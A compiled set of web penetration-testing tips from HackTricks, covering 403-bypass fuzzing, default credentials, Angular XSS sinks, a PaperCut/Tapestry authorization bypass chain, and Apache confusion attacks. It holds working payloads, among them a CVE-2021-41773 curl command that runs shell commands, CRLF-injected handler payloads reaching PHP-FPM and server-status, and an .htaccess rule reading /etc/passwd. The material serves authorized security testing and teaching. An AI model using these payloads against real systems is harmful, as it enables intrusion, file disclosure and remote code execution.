# Web (General) — Tips

1290 tips, payloads and methodology notes.

## **Brute Force**

- **Guess the password**: Test the following common credentials. Do you know something about the victim? Or the CTF challenge name? - [**Brute force**](../../generic-hacking/brute-force.md#http-brute)**:** Try basic, digest and NTLM auth.

```
:Common creds admin admin admin password admin 1234 admin admin1234 admin 123456 root toor test test guest guest
```

> Source: HackTricks

---

## **Parameter Manipulation**

- Change **param value**: From **`id=123` --> `id=124`** - Add additional parameters to the URL: `?`**`id=124` —-> `id=124&isAdmin=true`** - Remove the parameters - Re-order parameters - Use special characters. - Perform boundary testing in the parameters — provide values like _-234_ or _0_ or _99999999_ (just some example values).

> Source: HackTricks

---

## **Protocol version**

If the target uses HTTP/1.1, compare HTTP/1.0 and HTTP/2 behavior. Different front-end/backend protocol handling can expose inconsistent authorization or path normalization.

> Source: HackTricks

---

## HTTP Headers Fuzzing

- **Change Host header** to some arbitrary value ([that worked here](https://medium.com/@sechunter/exploiting-admin-panel-like-a-boss-fc2dd2499d31)) - Try other User-Agent values from a maintained fuzzing list. - **Fuzz HTTP headers**: test proxy-origin headers, a small authorized set of Basic/NTLM credentials, and related routing variations. `fuzzhttpbypass` automates many of these probes. - `X-Originating-IP: 127.0.0.1` - `X-Forwarded-For: 127.0.0.1` - `X-Forwarded: 127.0.0.1` - `Forwarded-For: 127.0.0.1` - `X-Remote-IP: 127.0.0.1` - `X-Remote-Addr: 127.0.0.1` - `X-ProxyUser-Ip: 127.0.0.1` - `X-Original-URL: 127.0.0.1` - `Client-IP: 127.0.0.1` - `True-Client-IP: 127.0.0.1` - `Cluster-Client-IP: 127.0.0.1` - `Host: localhost` If the **path is protected** you can try to bypass the path protection using these other headers: - `X-Original-URL: /admin/console` - `X-Rewrite-URL: /admin/console` - If the page is **behind a proxy**, the proxy may be enforcing the restriction while the backend applies different rules. Test [**HTTP Request Smuggling**](../../pentesting-web/http-request-smuggling/index.html) or [**hop-by-hop headers**](../../pentesting-web/abusing-hop-by-hop-headers.md) …

> Source: HackTricks

---

## HTTP Verbs/Methods Fuzzing

Try different methods against the same resource: `GET, HEAD, POST, PUT, DELETE, CONNECT, OPTIONS, TRACE, PATCH, INVENTED, HACK`. Only use state-changing methods when the assessment scope permits them. - Check the response headers, maybe some information can be given. For example, a **200 response** to **HEAD** with `Content-Length: 55` means that the **HEAD verb can access the info**. But you still need to find a way to exfiltrate that info. - Some frameworks honor headers such as `X-HTTP-Method-Override: PUT`, causing application routing to treat the request as a different method even though the HTTP request line is unchanged. - Use **`TRACE`** verb and if you are very lucky maybe in the response you can see also the **headers added by intermediate proxies** that might be useful.

> Source: HackTricks

---

## Path **Fuzzing**

If _/path_ is blocked: - Try using `/%2e/path` (if the access is blocked by a proxy, this could bypass the protection). Try also `/%252e**/path` (double URL encode) - Try **Unicode bypass**: _/**%ef%bc%8f**path_ (The URL encoded chars are like "/") so when encoded back it will be _//path_ and maybe you will have already bypassed the _/path_ name check - **Other path bypasses**: - `site.com/secret` → HTTP 403 Forbidden - `site.com/SECRET` → HTTP 200 OK - `site.com/secret/` → HTTP 200 OK - `site.com/secret/.` → HTTP 200 OK - `site.com//secret//` → HTTP 200 OK - `site.com/./secret/..` → HTTP 200 OK - `site.com/;/secret` → HTTP 200 OK - `site.com/.;/secret` → HTTP 200 OK - `site.com//;//secret` → HTTP 200 OK - `site.com/secret.json` → HTTP 200 OK (some Ruby routing stacks) - Use all [**this list**](https://github.com/danielmiessler/SecLists/blob/master/Fuzzing/Unicode.txt) in the following situations: - /FUZZsecret - /FUZZ/secret - /secretFUZZ - **Other API bypasses:** - /v3/users_data/1234 --> 403 Forbidden - /v1/users_data/1234 --> 200 OK - `{"id":111}` → 401 Unauthorized - `{"id":[111]}` → 200 OK - `{"id":{"id":111}}` → 200 OK - {"user_id":"\<legit_id>","user_id":"\<victims_id>"} …

> Source: HackTricks

---

## Basic Info

Web services are among the most **common and extensive attack surfaces**, and many different vulnerability classes can affect them. **Default ports:** 80 (HTTP) and 443 (HTTPS)

```bash
PORT STATE SERVICE 80/tcp open http 443/tcp open ssl/https
```

```bash
nc -v domain.com 80 # GET / HTTP/1.0 openssl s_client -connect domain.com:443 # GET / HTTP/1.0
```

> Source: HackTricks

---

## Methodology summary

> This methodology assumes that you are assessing one domain or subdomain at a time. Apply it to every discovered in-scope domain, subdomain, or IP address that exposes an unidentified web server. - [ ] Start by **identifying** the **technologies** used by the web server. Look for **tricks** to keep in mind during the rest of the test if you can successfully identify the tech. - [ ] Any **known vulnerability** of the version of the technology? - [ ] Is it using any **well-known technology**? Are there **useful techniques** for extracting more information? - [ ] Any **specialised scanner** to run (like wpscan)? - [ ] Launch **general-purpose scanners**. They may identify a vulnerability or provide useful information for manual testing. - [ ] Start with the **initial checks**: **robots**, **sitemap**, **404** error and **SSL/TLS scan** (if HTTPS). - [ ] Start **spidering** the web page: It's time to **find** all the possible **files, folders** and **parameters being used.** Also, check for **special findings**. - [ ] _Note that anytime a new directory is discovered during brute-forcing or spidering, it should be spidered._ - [ ] **Directory Brute-Forcing**: Try to brute force all …

> Source: HackTricks

---

## General purpose automatic scanners

```bash
nikto -h <URL> whatweb -a 4 <URL> wapiti -u <URL> W3af zaproxy #You can use an API nuclei -ut && nuclei -target <URL> # https://github.com/ignis-sec/puff (client side vulns fuzzer) node puff.js -w ./wordlist-examples/xss.txt -u "http://www.xssgame.com/f/m4KKGHi2rVUN/?query=FUZZ"
```

> Source: HackTricks

---

## Source Code Review

If the application's source code is available on **GitHub**, perform a white-box review and use the following information to improve black-box testing: - Is there a **Change-log or Readme or Version** file or anything with **version info accessible** via web? - How and where are **credentials** stored? Is any accessible file exposing usernames or passwords? - Are **passwords** in **plain text**, **encrypted** or which **hashing algorithm** is used? - Is it using any **master key** for encrypting something? Which **algorithm** is used? - Can you **access any of these files** exploiting some vulnerability? - Do GitHub issues (open or closed) or the commit history contain useful information, such as a password committed in an older revision?

> Source: HackTricks

---

## HackTricks Automatic Commands

HackTricks Automatic Commands ```yaml Protocol_Name: Web #Protocol Abbreviation if there is one. Port_Number: 80,443 #Comma separated if there is more than one. Protocol_Description: Web #Protocol Abbreviation Spelled out Entry_1: Name: Notes Description: Notes for Web Note: | https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/index.html Entry_2: Name: Quick Web Scan Description: Nikto and GoBuster Command: nikto -host {Web_Proto}://{IP}:{Web_Port} &&&& gobuster dir -w {Small_Dirlist} -u {Web_Proto}://{IP}:{Web_Port} && gobuster dir -w {Big_Dirlist} -u {Web_Proto}://{IP}:{Web_Port} Entry_3: Name: Nikto Description: Basic Site Info via Nikto Command: nikto -host {Web_Proto}://{IP}:{Web_Port} Entry_4: Name: WhatWeb Description: General purpose auto scanner Command: whatweb -a 4 {IP} Entry_5: Name: Directory Brute Force Non-Recursive Description: Non-Recursive Directory Brute Force Command: gobuster dir -w {Big_Dirlist} -u {Web_Proto}://{IP}:{Web_Port} Entry_6: Name: Directory Brute Force Recursive Description: Recursive Directory Brute Force Command: python3 {Tool_Dir}dirsearch/dirsearch.py -w {Small_Dirlist} -e php,exe,sh,py,html,pl -f -t 20 -u …
```

> Source: HackTricks

---

## Initial checks

**Default pages with interesting info:** - /robots.txt - /sitemap.xml - /crossdomain.xml - /clientaccesspolicy.xml - /.well-known/ - Check also comments in the main and secondary pages. **Forcing errors** Web servers may behave unexpectedly when malformed data is sent to them. This may expose vulnerabilities or disclose sensitive information. - Access **fake pages** like /whatever_fake.php (.aspx,.html,.etc) - **Add "[]", "]]", and "[["** in **cookie values** and **parameter** values to create errors - Generate error by giving input as **`/~randomthing/%s`** at the **end** of **URL** - Try **different HTTP Verbs** like PATCH, DEBUG or wrong like FAKE

> Source: HackTricks

---

## **Check if you can upload files (**[**PUT verb, WebDav**](put-method-webdav.md)**)**

If you find that **WebDav** is **enabled** but you don't have enough permissions for **uploading files** in the root folder try to: - **Brute Force** credentials - **Upload files** via WebDav to the **rest** of **found folders** inside the web page. You may have permissions to upload files in other folders.

> Source: HackTricks

---

## SSL/TLS vulnerabilities

- If the application does not enforce HTTPS for sensitive functionality, it may be vulnerable to man-in-the-middle attacks. - If the application is **sending sensitive data (passwords) using HTTP**. Then it's a high vulnerability. Use [**testssl.sh**](https://github.com/drwetter/testssl.sh) to check for vulnerabilities and [**a2sv**](https://github.com/hahwul/a2sv) to verify findings. Many bug-bounty programs do not accept low-impact TLS configuration reports:

```bash
./testssl.sh [--htmlfile] 10.10.10.10:443 #Use the --htmlfile to save the output inside an htmlfile also # You can also use other tools, by testssl.sh at this momment is the best one (I think) sslscan <host:port> sslyze --regular <ip:port>
```

Information about SSL/TLS vulnerabilities: - [https://www.gracefulsecurity.com/tls-ssl-vulnerabilities/](https://www.gracefulsecurity.com/tls-ssl-vulnerabilities/) - [https://www.acunetix.com/blog/articles/tls-vulnerabilities-attacks-final-part/](https://www.acunetix.com/blog/articles/tls-vulnerabilities-attacks-final-part/)

> Source: HackTricks

---

## Special findings

**While** performing the **spidering** and **brute-forcing** you could find **interesting** **things** that you have to **notice**. **Interesting files** - Look for **links** to other files inside the **CSS** files. - [If you find an exposed _**.git**_ directory, recover and inspect its repository data](git.md). - An exposed _**.env**_ file may contain API keys, database passwords, and other secrets. - If you find **API endpoints** you [should also test them](web-api-pentesting.md). These aren't files, but will probably "look like" them. - **JS files**: The spidering section lists tools that extract paths from JavaScript. Monitor discovered JavaScript files because a change may introduce vulnerable functionality; [**JSMon**](https://github.com/robre/jsmon) can help. - You should also check discovered JS files with [**RetireJS**](https://github.com/retirejs/retire.js/) or [**JSHole**](https://github.com/callforpapers-source/jshole) to find if it's vulnerable. - **Javascript Deobfuscator and Unpacker:** [https://lelinhtinh.github.io/de4js/](https://lelinhtinh.github.io/de4js/), [https://www.dcode.fr/javascript-unobfuscator](https://www.dcode.fr/javascript-unobfuscator) - …

> Source: HackTricks

---

## Framework architecture

In order to better understand the Angular basics, let’s go through its essential concepts. A common Angular project has the following structure:

```bash
my-workspace/ ├── ... #workspace-wide configuration files ├── src │ ├── app │ │ ├── app.module.ts #defines the root module, that tells Angular how to assemble the application │ │ ├── app.component.ts #defines the logic for the application's root component │ │ ├── app.component.html #defines the HTML template associated with the root component │ │ ├── app.component.css #defines the base CSS stylesheet for the root component │ │ ├── app.component.spec.ts #defines a unit test for the root component │ │ └── app-routing.module.ts #provides routing capability for the application │ ├── lib │ │ └── src #library-specific configuration files │ ├── index.html #main HTML page, where the component will be rendered in │ └── ... #application-specific configuration files ├── angular.json #provides workspace-wide and project-specific configuration defaults └── tsconfig.json #provides the base TypeScript configuration for projects in the workspace
```

According to the documentation, every Angular application has at least one component, the root …

> Source: HackTricks

---

## Sourcemap configuration

Angular compiles TypeScript into JavaScript according to `tsconfig.json` and builds the project according to `angular.json`. The `sourceMap` option enables or disables source maps and provides separate controls for scripts, styles, vendor code, and hidden map references.

```json
"sourceMap": { "scripts": true, "styles": true, "vendor": false, "hidden": false }
```

Source maps support debugging by mapping generated files back to their original sources. Public production maps can disclose otherwise hidden source and make analysis easier. If maps are unavailable, a reviewer can still inspect the compiled JavaScript for insecure patterns. The compiled Angular JavaScript is available in browser developer tools under Sources (or Debugger), commonly as `[id].main.js`. It may end with `//# sourceMappingURL=[id].main.js.map`; setting **`hidden`** to **`true`** omits that pointer but can still generate a map for private error-reporting workflows. Disabling script source maps prevents retrieval of the map, not the compiled JavaScript. Source maps can also be enabled during a build with `ng build --source-map`.

> Source: HackTricks

---

## The Checklist

Checklist [from here](https://lsgeurope.com/post/angular-security-checklist). * [ ] Angular is considered a client-side framework and is not expected to provide server-side protection * [ ] Sourcemap for scripts is disabled in the project configuration * [ ] Untrusted user input is always interpolated or sanitized before being used in templates * [ ] The user has no control over server-side or client-side templates * [ ] Untrusted user input is sanitized using an appropriate security context before being trusted by the application * [ ] `BypassSecurity*` methods are not used with untrusted input * [ ] Untrusted user input is not passed to Angular classes such as `ElementRef` , `Renderer2` and `Document`, or other JQuery/DOM sinks

> Source: HackTricks

---

## HTML injection

This vulnerability occurs when user input is bound to `innerHTML`, `outerHTML`, or an iframe's `srcdoc`. Angular interprets the value as HTML and sanitizes it with `SecurityContext.HTML`. Benign HTML injection can therefore remain visible while known executable constructs are removed; XSS becomes possible when sanitization is bypassed, an unsafe sink is used, or a sanitizer discrepancy is found. Example of using `innerHTML`:

```jsx
//app.component.ts import { Component} from '@angular/core'; @Component({ selector: 'app-root', templateUrl: './app.component.html' }) export class AppComponent{ //define a variable with user input test = "<script>alert(1)</script><h1>test</h1>"; } //app.component.html
```

The result is `<h1>test</h1>`.

> Source: HackTricks

---

## Angular classes

* According to Angular documentation, Angular `Document` is the same as the DOM document, which means it is possible to use common vectors for the DOM document to exploit client-side vulnerabilities in the Angular. `Document.location` properties and methods might be sinks for successful open redirect attacks as shown in the example:

```tsx
//app.component.ts import { Component, Inject } from '@angular/core'; import { DOCUMENT } from '@angular/common'; @Component({ selector: 'app-root', templateUrl: './app.component.html', styleUrls: ['./app.component.css'] }) export class AppComponent { constructor(@Inject(DOCUMENT) private document: Document) { } goToUrl(): void { this.document.location.href = 'https://google.com/about'; } } //app.component.html <button type="button" (click)="goToUrl()">Click me!</button>
```

* During the research phase, we also reviewed Angular `Location` class for open redirect vulnerabilities, but no valid vectors were found. `Location` is an Angular service that applications can use to interact with a browser's current URL. This service has several methods to manipulate the given URL - `go()` , `replaceState()`, and `prepareExternalUrl()`. However, we cannot …

> Source: HackTricks

---

## DOM interfaces

According to the W3C documentation, the `window.location` and `document.location` objects are treated as aliases in modern browsers. That is why they have similar implementation of some methods and properties, which might cause an open redirect and DOM XSS with `javascript://` schema attacks as mentioned below. * `window.location.href`(and `document.location.href`) The canonical way to get the current DOM location object is using `window.location`. It can also be used to redirect the browser to a new page. As a result, having control over this object allows us to exploit an open redirect vulnerability. ```tsx //app.component.ts ... export class AppComponent { goToUrl(): void { window.location.href = "https://google.com/about" } } //app.component.html <button type="button" (click)="goToUrl()">Click me!</button> ``` The exploitation process is identical for the following scenarios. * `window.location.assign()`(and `document.location.assign()`) This method causes the window to load and display the document at the URL specified. If we have control over this method, it might be a sink for an open redirect attack. ```tsx //app.component.ts ... export class AppComponent { goToUrl(): void …
```

> Source: HackTricks

---

## Client-Side Rendering (CSR)

Angular leverages templates to construct pages dynamically. The approach entails enclosing template expressions for Angular to evaluate within double curly brackets (``). In this way, the framework offers additional functionality. For instance, a template such as `` would display as 2. Typically, Angular escapes user input that could be interpreted as markup or template syntax (for example, characters such as \`< > ' " \`\`). Exploitation may therefore require bypassing these restrictions, such as by using functions that construct JavaScript strings without blacklisted characters. The exact payload depends on the available Angular context, properties, and variables. A template-injection payload may look like this:

```jsx
//app.component.ts const _userInput = '' @Component({ selector: 'app-root', template: '<h1>title</h1>' + _userInput })
```

As shown above, `constructor` refers to the object's `constructor` property and may enable arbitrary code execution when attacker input is concatenated into a template that the application compiles at runtime. Normal interpolation treats the same input as data and does not compile it as a new template.

> Source: HackTricks

---

## Server-Side Rendering (SSR)

Unlike CSR, which occurs in the browser’s DOM, Angular Universal is responsible for SSR of template files. These files are then delivered to the user. Despite this distinction, Angular Universal applies the same sanitization mechanisms used in CSR to enhance SSR security. A template injection vulnerability in SSR can be spotted in the same way as in CSR, because the used template language is the same. Of course, there also is a possibility of introducing new template injection vulnerabilities when employing third-party template engines such as Pug and Handlebars.

> Source: HackTricks

---

## Angular classes

There are some classes that can be used to work with DOM elements in Angular: `ElementRef`, `Renderer2`, `Location` and `Document`. A detailed description of the last two classes is given in the **Open redirects** section. The main difference between the first two is that the `Renderer2` API provides a layer of abstraction between the DOM element and the component code, whereas `ElementRef` just holds a reference to the element. Therefore, according to Angular documentation, `ElementRef` API should only be used as a last resort when direct access to the DOM is needed. * `ElementRef` contains the property `nativeElement`, which can be used to manipulate the DOM elements. However, improper usage of `nativeElement` can result in an XSS injection vulnerability, as shown below: ```tsx //app.component.ts import { Component, ElementRef, ViewChild, AfterViewInit } from '@angular/core'; @Component({ selector: 'app-root', templateUrl: './app.component.html', styleUrls: ['./app.component.css'] }) export class AppComponent { ... constructor(private elementRef: ElementRef) { const s = document.createElement('script'); s.type = 'text/javascript'; s.textContent = 'alert("Hello World")'; …
```

> Source: HackTricks

---

## DOM interfaces

As previously stated, we can directly access the DOM using the _Document_ interface. If user input is not validated beforehand, it can lead to cross-site scripting (XSS) vulnerabilities. We used the `document.write()` and `document.createElement()` methods in the examples below:

```jsx
//app.component.ts 1 import { Component} from '@angular/core'; @Component({ selector: 'app-root', template: '' }) export class AppComponent{ constructor () { document.open(); document.write("<script>alert(document.domain)</script>"); document.close(); } } //app.component.ts 2 import { Component} from '@angular/core'; @Component({ selector: 'app-root', template: '' }) export class AppComponent{ constructor () { var d = document.createElement('script'); var y = document.createTextNode("alert(1)"); d.appendChild(y); document.body.appendChild(d); } } //app.component.ts 3 import { Component} from '@angular/core'; @Component({ selector: 'app-root', template: '' }) export class AppComponent{ constructor () { var a = document.createElement('img'); a.src='1'; a.setAttribute('onerror','alert(1)'); document.body.appendChild(a); } }
```

> Source: HackTricks

---

## jQuery

… jQuery is a JavaScript library that may be used alongside Angular to manipulate DOM objects. Methods that accept HTML strings can introduce XSS when passed untrusted input, so the following patterns remain relevant in Angular projects that also depend on jQuery. * The `html()` method gets the HTML contents of the first element in the set of matched elements or sets the HTML contents of every matched element. However, by design, any jQuery constructor or method that accepts an HTML string can potentially execute code. This can occur by injection of `<script>` tags or use of HTML attributes that execute code as shown in the example.

```tsx
//app.component.ts import { Component, OnInit } from '@angular/core'; import * as $ from 'jquery'; @Component({ selector: 'app-root', templateUrl: './app.component.html', styleUrls: ['./app.component.css'] }) export class AppComponent implements OnInit { ngOnInit() { $("button").on("click", function() { $("p").html("<script>alert(1)</script>"); }); } } //app.component.html <button>Click me</button> some text here
```

* The `jQuery.parseHTML()` method uses native methods to convert the string to a set of DOM nodes, which can then be inserted into …

> Source: HackTricks

---

## What is Angular

Angular is a **powerful**, **open-source** front-end framework maintained by **Google**. It uses **TypeScript** to improve code readability and debugging. Angular's template sanitization reduces common client-side vulnerabilities such as **XSS**, but it does not prevent application-logic flaws such as **open redirects**. Angular can also render on the **server side**, so both client- and server-side trust boundaries require review.

> Source: HackTricks

---

## Apache Tapestry

Apache Tapestry applications can expose component actions through the `direct` engine service. In Tapestry 3, a normal direct request identifies the page to render and a component path; a **complex direct** request additionally identifies a different page that owns the component.

> Source: HackTricks

---

## Complex-direct component authorization mismatch

The framework activates the render page, resolves the component from the separately supplied component page, and then triggers that component. Therefore, applications must authorize both the requested action and the page that owns it; checking only the render page creates an object-level authorization bypass. A useful generalized request shape is:

```http
POST /app?service=direct/<state>/<public-render-page>/<restricted-component-page>/<component-path> HTTP/1.1 Host: target
```

To test this safely, capture a legitimate direct-component request and preserve its method, body, hidden form state, and component path. Then keep the restricted component page/action constant while substituting render pages that are reachable without a session, such as error, exception, login, landing, or home pages. Compare both the response and the server-side effect: an error response does not prove that the component was not triggered. PaperCut exposed this mismatch through requests such as the following. In that implementation, the first context segment was not security-sensitive and accepted values other than `1`; `Error` could be replaced with other public pages while the privileged component page …

> Source: HackTricks

---

## Patch-bypass testing

Do not validate a fix only with the public page used in the original proof of concept. Re-run the same restricted component request with every unauthenticated render page and with equivalent route encodings. A denylist for names such as `Error` and `Exception` remains bypassable if `Home` or another public page still reaches the component; the durable fix is to authorize the component action and its owning page independently of the page selected for rendering.

> Source: HackTricks

---

## Turning exposed configuration components into execution

After reaching a privileged configuration component, look for a complete server-side database execution primitive: attacker-controlled driver class, JDBC URL, query text, enable/disable state, and an ordinary workflow that opens the connection or evaluates the query. PaperCut's external identity lookup exposed exactly these controls; invoking a user/card search consumed the modified configuration. The reported chain used a bundled Derby driver and a `CALL` into `foreignViews` to make Derby open an H2 JDBC URL. H2 then processed an inline `INIT` statement that created a JavaScript-backed trigger; because Nashorn was present, the script could reach Java APIs and start an OS process. This illustrates a broader audit rule: enumerate **every JDBC driver already on the application classpath** and test whether one engine can bridge into another engine's initialization, alias, procedure, trigger, scripting, or class-loading features. See [H2 - Java SQL database](h2-java-sql-database.md) for H2 `INIT`, aliases, and scripted-trigger primitives.

> Source: HackTricks

---

## CVE-2021-41773

```bash
curl http://172.18.0.15/cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/bin/sh --data 'echo Content-Type: text/plain; echo; id; uname' uid=1(daemon) gid=1(daemon) groups=1(daemon) Linux
```

> Source: HackTricks

---

## Confusion Attack <a href="#a-whole-new-attack-confusion-attack" id="a-whole-new-attack-confusion-attack"></a>

Orange introduced and documented these attack classes in [**this research post**](https://blog.orange.tw/2024/08/confusion-attacks-en.html?m=1); the following is a summary. Apache modules process and mutate the same request record in stages. Semantic disagreement between modules can cause an early module to place unexpected data in a field that a later module interprets as a path, handler, or URL.

> Source: HackTricks

---

## **Invoke Arbitrary Handlers**

If an attacker controls the **`Content-Type`** header in a server response, they may be able to **invoke arbitrary module handlers**. Although most request processing has finished by then, a local redirect can restart processing: when a CGI response uses a local-path `Location` value, Apache internally reprocesses the specified path. [RFC 3875, section 6.2.2](https://datatracker.ietf.org/doc/html/rfc3875#section-6.2.2) defines CGI local-redirect response behavior: > The CGI script can return a URI path and query-string (‘local-pathquery’) for a local resource in a Location header field. This indicates to the server that it should reprocess the request using the path specified. This attack therefore requires one of the following vulnerabilities: - CRLF Injection in the CGI response headers - SSRF with complete control of the response headers

> Source: HackTricks

---

## **Arbitrary Handler to Access Local Unix Domain Socket**

Access PHP-FPM’s local Unix Domain Socket to execute a PHP backdoor located in `/tmp/`:

```
http://server/cgi-bin/redir.cgi?r=http://%0d%0a Location:/ooo %0d%0a Content-Type:proxy:unix:/run/php/php-fpm.sock|fcgi://127.0.0.1/tmp/ooo.php %0d%0a %0d%0a
```

> Source: HackTricks

---

## **Arbitrary Handler to Full SSRF**

Redirecting to `mod_proxy` to access any protocol on any URL:

```
http://server/cgi-bin/redir.cgi?r=http://%0d%0a Location:/ooo %0d%0a Content-Type:proxy: http://example.com/%3F %0d%0a %0d%0a
```

However, the `X-Forwarded-For` header is added preventing access to cloud metadata endpoints.

> Source: HackTricks

---

## **Arbitrary Handler to Information Disclosure**

For example `/server-status` should only be accessible locally:

```xml
<Location /server-status> SetHandler server-status Require local </Location>
```

It may be possible to reach it by setting `Content-Type` to `server-status` and returning a `Location` header that begins with `/`.

```
http://server/cgi-bin/redir.cgi?r=http:// %0d%0a Location:/ooo %0d%0a Content-Type:server-status %0d%0a %0d%0a
```

> Source: HackTricks

---

## DocumentRoot Confusion

```bash
DocumentRoot /var/www/html RewriteRule ^/html/(.*)$ /$1.html
```

The preceding rewrite can make Apache test the path relative to both the `DocumentRoot` and the filesystem root. For example, a request to `https://server/abouth.html` may check `/var/www/html/about.html` and `/about.html`, creating a filesystem-access primitive when other authorization conditions also permit it.

> Source: HackTricks

---

## **Jailbreak from Local Gadgets**

It's also possible to jailbreak from the allowed folders by following symlinks generated by installed software in those folders, like: - **Cacti Log**: `/usr/share/cacti/site/` -> `/var/log/cacti/` - **Solr Data**: `/usr/share/solr/data/` -> `/var/lib/solr/data` - **Solr Config**: `/usr/share/solr/conf/` -> `/etc/solr/conf/` - **MediaWiki Config**: `/usr/share/mediawiki/config/` -> `/var/lib/mediawiki/config/` - **SimpleSAMLphp Config**: `/usr/share/simplesamlphp/config/` -> `/etc/simplesamlphp/` Moreover, abusing symlinks it was possible to obtain **RCE in Redmine.**

> Source: HackTricks

---

## **Local Gadgets Manipulation**

The main problem with the previous attack is that by default most access over the filesystem will be denied as in Apache HTTP Server’s [configuration template](https://github.com/apache/httpd/blob/trunk/docs/conf/httpd.conf.in#L115):

```xml
<Directory /> AllowOverride None Require all denied </Directory>
```

However, [Debian/Ubuntu](https://sources.debian.org/src/apache2/2.4.62-1/debian/config-dir/apache2.conf.in/#L165) operating systems by default allow `/usr/share`:

```xml
<Directory /usr/share> AllowOverride None Require all granted </Directory>
```

Therefore, it would be possible to **abuse files located inside `/usr/share` in these distributions.** **Local Gadget to Information Disclosure** - **Apache HTTP Server** with **websocketd** may expose the **dump-env.php** script at **/usr/share/doc/websocketd/examples/php/**, which can leak sensitive environment variables. - Servers with **Nginx** or **Jetty** might expose sensitive web application information (e.g., **web.xml**) through their default web roots placed under **/usr/share**: - **/usr/share/nginx/html/** - **/usr/share/jetty9/etc/** - **/usr/share/jetty9/webapps/** **Local Gadget to XSS** - On Ubuntu Desktop with …

> Source: HackTricks

---

## **Server-Side Source Code Disclosure**

- **Disclose CGI Source Code** Just adding a %3F at the end is enough to leak the source code of a cgi module:

```bash
curl http://server/cgi-bin/download.cgi # the processed result from download.cgi curl http://server/html/usr/lib/cgi-bin/download.cgi%3F # #!/usr/bin/perl # use CGI; # ... # # the source code of download.cgi
```

- **Disclose PHP Source Code** If a server has different domains with one of them being a static domain, this can be abused to traverse the file system and leak php code:

```bash
# Leak the config.php file of the www.local domain from the static.local domain curl http://www.local/var/www.local/config.php%3F -H "Host: static.local" # the source code of config.php
```

> Source: HackTricks

---

## **ACL Bypass**

It's possible to access files the user shouldn't be able to access even if the access should be denied with configurations like:

```xml
<Files "admin.php"> AuthType Basic AuthName "Admin Panel" AuthUserFile "/etc/apache2/.htpasswd" Require valid-user </Files>
```

This is because by default PHP-FPM will receive URLs ending in `.php`, like `http://server/admin.php%3Fooo.php` and because PHP-FPM will remove anything after the character `?`, the previous URL will allow to load `/admin.php` even if the previous rule prohibited it.

> Source: HackTricks

---

## Truncation

The **`mod_rewrite`** will trim the content of `r->filename` after the character `?` ([_**modules/mappers/mod_rewrite.c#L4141**_](https://github.com/apache/httpd/blob/2.4.58/modules/mappers/mod_rewrite.c#L4141)). This isn't totally wrong as most modules will treat `r->filename` as an URL. Bur in other occasions this will be treated as file path, which would cause a problem. - **Path Truncation** It's possible to abuse `mod_rewrite` like in the following rule example to access other files inside the file system, removing the last part of the expected path adding simply a `?`: ```bash RewriteEngine On RewriteRule "^/user/(.+)$" "/var/user/$1/profile.yml" # Expected curl http://server/user/orange # the output of file `/var/user/orange/profile.yml` # Attack curl http://server/user/orange%2Fsecret.yml%3F # the output of file `/var/user/orange/secret.yml` ``` - **Mislead RewriteFlag Assignment** In the following rewrite rule, as long as the URL ends in .php it's going to be treated and executed as php. Therefore, it's possible send a URL that ends in .php after the `?` char while loading in the path a different type of file (like an image) with malicious php code inside of it: ```bash …
```

> Source: HackTricks

---

## Handler Confusion <a href="#id-3-handler-confusion" id="id-3-handler-confusion"></a>

This attack exploits the overlap in functionality between the `AddHandler` and `AddType` directives, which both can be used to **enable PHP processing**. Originally, these directives affected different fields (`r->handler` and `r->content_type` respectively) in the server's internal structure. However, due to legacy code, Apache handles these directives interchangeably under certain conditions, converting `r->content_type` into `r->handler` if the former is set and the latter is not. Moreover, in the Apache HTTP Server (`server/config.c#L420`), if `r->handler` is empty before executing `ap_run_handler()`, the server **uses `r->content_type` as the handler**, effectively making `AddType` and `AddHandler` identical in effect.

> Source: HackTricks

---

## **Overwrite Handler to Disclose PHP Source Code**

This [**talk**](https://web.archive.org/web/20210909012535/https://zeronights.ru/wp-content/uploads/2021/09/013_dmitriev-maksim.pdf) presented a vulnerability in which an incorrect client `Content-Length` could make Apache **return PHP source code**. Error handling between ModSecurity and the Apache Portable Runtime (APR) produced a double response that overwrote `r->content_type` with `text/html`.\ Because ModSecurity did not handle the return values correctly, Apache returned the PHP source instead of passing it to the PHP handler. > [!NOTE] > The original research initially marked this issue as undisclosed. Consult Apache's current security advisories before testing version-specific behavior.

> Source: HackTricks

---

## Executable PHP extensions

Check which modules and handlers the Apache server has enabled. Run:

```bash
grep -R -B1 "httpd-php" /etc/apache2
```

Also, some places where you can find this configuration is:

```bash
/etc/apache2/mods-available/php5.conf /etc/apache2/mods-enabled/php5.conf /etc/apache2/mods-available/php7.3.conf /etc/apache2/mods-enabled/php7.3.conf
```

> Source: HackTricks

---

## High-value Apache handlers to enumerate

Before going deep into rewrites, quickly check the built-in handlers because they can disclose exactly the Apache-specific pivots you need. - **`/server-status`** and especially **`/server-status?auto`** may expose current requests, client IPs, vhosts, and worker state. With **`ExtendedStatus On`** you can often recover internal paths, admin URLs, or tokens embedded in request lines. - **`/server-info`** accepts useful queries such as **`?config`**, **`?list`**, **`?server`**, **`?providers`**, or **`?<module>`** and can dump parsed configuration: **`DocumentRoot`**, **`ProxyPass`**, **`ScriptAlias`**, **`SetHandler`**, auth rules, backend hosts, and loaded modules. - **`/balancer-manager`** can reveal **`BalancerMember`** backends, routes, **`stickysession`** names, and worker state. If write access is exposed, you may also be able to disable backends or change weights. Quick checks: ```bash for u in /server-status /server-status?auto /server-info /server-info?config /server-info?list /balancer-manager; do echo "### $u" curl -sk -i "https://target$u" | sed -n '1,40p' done ``` If **`server-info?config`** is exposed, immediately grep for Apache-specific pivots: ```bash curl -sk …
```

> Source: HackTricks

---

## LFI via .htaccess ErrorDocument file provider (ap_expr)

If you can control a directory’s .htaccess and AllowOverride includes FileInfo for that path, you can turn 404 responses into arbitrary local file reads using the ap_expr file() function inside ErrorDocument. - Requirements: - Apache 2.4 with expression parser (ap_expr) enabled (default in 2.4). - The vhost/dir must allow .htaccess to set ErrorDocument (AllowOverride FileInfo). - The Apache worker user must have read permissions on the target file. .htaccess payload:

```apache
# Optional marker header just to identify your tenant/request path Header always set X-Debug-Tenant "demo" # On any 404 under this directory, return the contents of an absolute filesystem path ErrorDocument 404 %{file:/etc/passwd}
```

Trigger by requesting any non-existing path below that directory, for example when abusing userdir-style hosting:

```bash
curl -s http://target/~user/does-not-exist | sed -n '1,20p'
```

